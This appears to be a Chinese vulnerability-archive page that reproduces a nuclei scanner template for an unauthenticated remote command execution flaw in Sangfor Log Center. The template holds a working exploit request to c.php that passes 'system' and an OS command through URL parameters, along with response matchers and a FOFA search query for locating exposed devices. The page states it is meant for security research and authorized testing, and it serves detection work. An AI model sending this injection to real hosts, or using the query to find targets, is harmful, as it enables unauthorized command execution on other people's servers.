---
title: 'sangfor-cphp-rce: Sangfor Log Center - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor Log Center
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-cphp-rce.yaml
biupoc_url: https://poc.biu.life/ti/9R0Ipf80idDgFv8yceFh_ZmyoNezTgX2goF9mO_Lvx77_o5DnyILz_iqMF6ouxuI7-uRWDwibUsz9qfm53V5oBtKFXa7iw8adspA-2jZEUNCTPU
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/sangfor_cphp_rce/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://github.com/master-abc/cve/issues/14
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://www.thehackerwire.com/sangfor-om-rce-via-command-injection/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://www.sangfor.com/support/security-advisory
- https://blog.csdn.net/m0_48520508/article/details/108125695
---

# sangfor-cphp-rce: Sangfor Log Center - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9R0Ipf80idDgFv8yceFh_ZmyoNezTgX2goF9mO_Lvx77_o5DnyILz_iqMF6ouxuI7-uRWDwibUsz9qfm53V5oBtKFXa7iw8adspA-2jZEUNCTPU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor Log Center
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor Log Center is vulnerable to RCE.

## PoC

```yaml
id: sangfor-cphp-rce

info:
  name: Sangfor Log Center - Remote Command Execution
  author: DhiyaneshDk
  severity: critical
  description: Sangfor Log Center is vulnerable to RCE.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E6%97%A5%E5%BF%97%E4%B8%AD%E5%BF%83%20c.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?plain=1
  metadata:
    verified: true
    max-request: 1
    fofa-query: "isHighPerformance : !!SFIsHighPerformance"
  tags: sangfor,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tool/log/c.php?strip_slashes=system&host=ipconfig"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Windows IP"
          - "Log Helper"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022027457dbcaafdb8941f869ba6e86f0f3774e159671f613a70c85ba3d20d4ad9ac02207110f34387c2b8dfd18e25351e875835ec7d0e8f5cedc808302e3d8cb35875c6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-cphp-rce-sangfor-log-center-remote-command-execution.yaml`](../../pocs/2025/2025_sangfor-cphp-rce-sangfor-log-center-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-cphp-rce.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/sangfor_cphp_rce/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://github.com/master-abc/cve/issues/14
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://www.thehackerwire.com/sangfor-om-rce-via-command-injection/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://www.sangfor.com/support/security-advisory
- https://blog.csdn.net/m0_48520508/article/details/108125695
